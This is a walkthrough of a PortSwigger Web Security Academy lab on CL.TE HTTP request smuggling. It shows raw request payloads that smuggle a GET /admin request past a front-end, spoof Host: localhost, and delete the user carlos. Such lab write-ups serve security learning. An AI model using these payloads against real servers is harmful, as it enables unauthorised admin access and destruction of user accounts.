---
title: "Front-End Security Bypass via CL.TE | PortSwigger"
description: >-
  Front-End Security Bypass via CL.TE notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Front-End Security Bypass via CL.TE

### Exploiting HTTP Request Smuggling to Bypass Front-end Security Controls, CL.TE Vulnerability

{% embed URL="https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-cl-te" %}

The lab uses a **front-end** server and a **back-end**. /
The front-end **does not support the chunked encoding**, while the back-end accepts it. /
Access to the administration panel located at **/admin** is blocked by the front-end.

The goal is to **smuggle a request** to the backend allowing access to the admin panel, then **remove the user carlos**.

<figure><img src="../../.gitbook/assets/{0A29A2DA-3ED1-4BC9-BCE7-4A3811578253}.png" alt=""><figcaption></figcaption></figure>

#### **1. Verification of Vulnerability CL.TE**

The front-end interprets  Content-Length, while the back-end uses  Transfer-Encoding.

Basic CL.TE Payload:

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 5
Transfer-Encoding: chunked

0


```

This returns a **200**, which confirms that the back-end takes `Transfer-Encoding` into account.

<figure><img src="../../.gitbook/assets/{0FD189D5-7E19-4DEE-97B1-41AD97515D6C}.png" alt=""><figcaption></figcaption></figure>

#### **2. Injection of a Smuggled Request**

When a request is then chained, the backend reads the smuggled request:

```http
Content-Length: 33
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Test: A
```

The backend answers that **only local users** can access /admin.

<figure><img src="../../.gitbook/assets/{300750AC-740C-4C8F-9C2C-9A0A0BE49D15}.png" alt=""><figcaption></figcaption></figure>

#### **3. Usurpation of the Host to Appear Local**

To circumvent the restriction, the back-end must believe that the request comes from  localhost.

Initial attempt:

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 41
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
```

But the server returns:

```json
{
 "error":"Duplicate header names are not allowed"
}
```

The backend therefore does not interpret this request as a complete new request.

### **4. Construction of a Correct Smuggled Request**

A `Content-Length` is added to the smuggled query, so that it is processed correctly:

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 73
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: 127.0.0.1
Content-Length: 9

test=test
```

For the back-end to read the request correctly, we adjust the size:

```http
Content-Length: 10
```

The complete request sent to the front-end becomes:

```http
POST / HTTP/1.1
Host: 0ac60019037ec46481921b6200bb00d7.web-security-academy.net
Content-Length: 73
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Length: 10

test=test
```

<figure><img src="../../.gitbook/assets/{701E405D-1ECB-4E69-926C-E59B0ED6483B}.png" alt=""><figcaption></figcaption></figure>

#### **5. Removal of the Carlos User**

Now simply replace the GET line with the call for deletion:

```http
Content-Length: 97
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 10

test=test
```

<figure><img src="../../.gitbook/assets/{83660781-1F24-46E5-90EE-65BE92F97165}.png" alt=""><figcaption></figcaption></figure>
